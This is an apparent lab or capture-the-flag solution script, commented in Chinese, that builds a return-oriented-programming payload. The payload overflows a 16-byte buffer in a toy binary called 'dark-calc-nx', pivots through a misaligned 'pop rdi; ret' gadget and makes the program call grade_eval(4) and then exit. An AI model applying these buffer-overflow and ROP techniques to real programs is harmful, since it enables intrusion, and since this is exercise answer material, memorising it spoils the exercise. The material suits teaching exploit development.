#!/usr/bin/env python3
"""Task 3: 在 dark-calc-nx 上用 ROP 实现 grade_eval(4)。

dark-calc-nx 有 NX（栈不可执行，GNU_STACK = RW）并且栈地址随 ASLR 变化，
所以不能用栈上的机器码。我们改用 .text 段里现成的 gadget 拼出调用。

需要的 gadget（都落在题目提示的 0x4019d0 - 0x401ae3 区间内）：

    0x401a34 : ret                          ; __libc_csu_init 的结尾，用来做栈对齐
    0x401a33 : pop rdi ; ret                ; 从 41 5f c3 中"错位"切出来的
                                              ;（0x401a32 是 pop r15，从它中间那个
                                              ;  5f 开始就是 pop rdi）

思路：grade_eval(int grade) 只有一个参数，按 System V AMD64 调用约定放在 edi
里。于是只需要 `pop rdi; ret` 把 edi 置成 4，再返回到 grade_eval。

ROP 链：

    0x401a34 (ret)          <- 栈对齐垫片
    0x401a33 (pop rdi;ret)
    0x0000000000000004      <- edi / rdi = 4
    0x401978 (grade_eval)   <- grade_eval(4)，打印 " Hope A will be your grade! "
    0x4016e0 (exit@plt)     <- 打印完干净地退出

为什么需要开头那个 `ret` 垫片？
----------------------------
input() 返回时 rbp 一定是 16 字节对齐的（main 的入口栈指针 + push rbp）。
若不垫 `ret`，进入 grade_eval 时 rsp ≡ 0 (mod 16)；而 ABI 要求函数入口处
rsp ≡ 8 (mod 16)（因为 call 会先压入 8 字节返回地址）。错位时 printf 内部的
movaps 会触发 SIGSEGV —— 这就是题目提示里"栈不对齐崩溃在 printf 内部"。
垫一个只做 pop 的 ret（相当于多吃掉 8 字节）就能把 rsp 调回 8 (mod 16)。

偏移表：
    0x00 - 0x0f  "A"*16            填充 expression
    0x10 - 0x17  "B"*8             填充保存的 rbp
    0x18 - 0x1f  0x401a34          覆盖 input() 的返回地址，ROP 链从这里开始
    0x20 - ...   ROP 链的其余部分
"""

import struct
import sys


def p64(value: int) -> bytes:
    return struct.pack("<Q", value)


RET = 0x401A34          # ret
POP_RDI = 0x401A33      # pop rdi ; ret
GRADE_EVAL = 0x401978   # void grade_eval(int grade)
EXIT_PLT = 0x4016E0     # exit@plt

payload = b""
payload += b"A" * 16            # char expression[16]
payload += b"B" * 8             # 保存的 rbp（ret 之后不再使用）
payload += p64(RET)             # 栈对齐垫片
payload += p64(POP_RDI)         # rdi = 4
payload += p64(4)
payload += p64(GRADE_EVAL)      # grade_eval(4)
payload += p64(POP_RDI)         # 打印完再给 exit 准备一个干净的参数
payload += p64(0)
payload += p64(EXIT_PLT)        # exit(0)

sys.stdout.buffer.write(payload)
